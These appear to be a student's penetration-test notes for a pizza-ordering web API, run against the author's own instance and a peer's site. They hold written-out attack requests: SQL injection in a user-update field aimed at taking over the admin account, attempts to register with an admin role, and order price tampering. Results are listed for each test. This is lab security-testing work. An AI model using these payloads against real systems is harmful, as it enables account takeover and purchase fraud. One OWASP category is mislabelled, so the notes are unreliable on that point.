## Pre-attack setup:

# Create user 1 (Audit A)
 
POST{baseurl}/api/auth
Content-Type: application/json

{"name":"Audit A","email":"audit-a@example.test","password":"1234"}

# Stash the token that was returned
DINER_A_TOKEN


# Test 1: See users without an admin role - A01: Broken Access Control
GET {baseurl}/api/user?page=1&limit=10
Authorization: Bearer DINER_A_TOKEN

# Test 2: Give a malformed request, and look for a stack trace - AO04: Cryptographic Failures

POST {baseurl}/api/auth
Content-Type: application/json

{ //Intentionally left cut off

# Test 3: Database Injection 

First, see if the user endpoint allows for injection.

PUT {baseurl}/api/user/DINER_A_ID
Authorization: Bearer DINER_A_TOKEN
Content-Type: application/json

{
  "name": "Audit', name='SQLi confirmed",
  "email": "audit-a@example.test",
  "password": "LabOnly-ChangeMe-42!"
}

If the response set the name to ‘SQLi confirmed’, then we are in business for this endpoint.

Use this to get the admin account. 

PUT {baseurl}/api/user/DINER_A_ID
Authorization: Bearer DINER_A_TOKEN
Content-Type: application/json

{
  "name": "Audit' WHERE id IN (SELECT userId FROM userRole WHERE role='admin') LIMIT 1 -- ",
  "email": "takeover-test@example.test",
  "password": "LabOnly-NewPassword-42!"
}

# Test 4: Create an admin account at registration - A01: Broken Access Control

POST {baseurl}/api/auth
Content-Type: application/json
{
  "name": "Role Test",
  "email": "role-test@example.test",
  "password": "LabOnly-ChangeMe-42!",
  "roles": [{"role": "admin"}]
}

# Test 5: Purchase a pizza for cheap - AO6: Insecure design

POST {baseurl}/api/order
Authorization: Bearer DINER_A_TOKEN
Content-Type: application/json

{
  "franchiseId": "TEST_FRANCHISE_ID",
  "storeId": "TEST_STORE_ID",
  "items": [
    {
      "menuId": "0",
      "description": "Test item",
      "price": 0.0001
    }
  ]
}


## Test Results:
# Against self: 
Test 1 - failure; 403 response
Test 2 - success! A full stack trace was returned, exposing some of the backend architecture. This could be extended to any exposed endpoint to probe and get a significant understanding of the backend architecture.

Test 3 - Failure*, the request either errored out (couldn’t parse JSON) or it gave a 401 response.
*: A stack trace was returned on error, which is still a failure of cryptography.

Test 4 - Failure. The server DID create the user, but the assigned role was diner, instead of admin.

Test 5 - Success! The server gave out a pizza at a fraction of its normal cost.

# Against Bjorn Gray:
https://pizza-service.graymustang.click/ 

Test 1 - failure. 401 error.

Test 2 - Failure, 400 response

Test 3 - Failure, reports 400 error.

Test 4 - Failure. The server DID create the user, but the assigned role was diner, instead of admin.

Test 5 - Failure. Server DID accept the request, but returned the price as the proper price. 

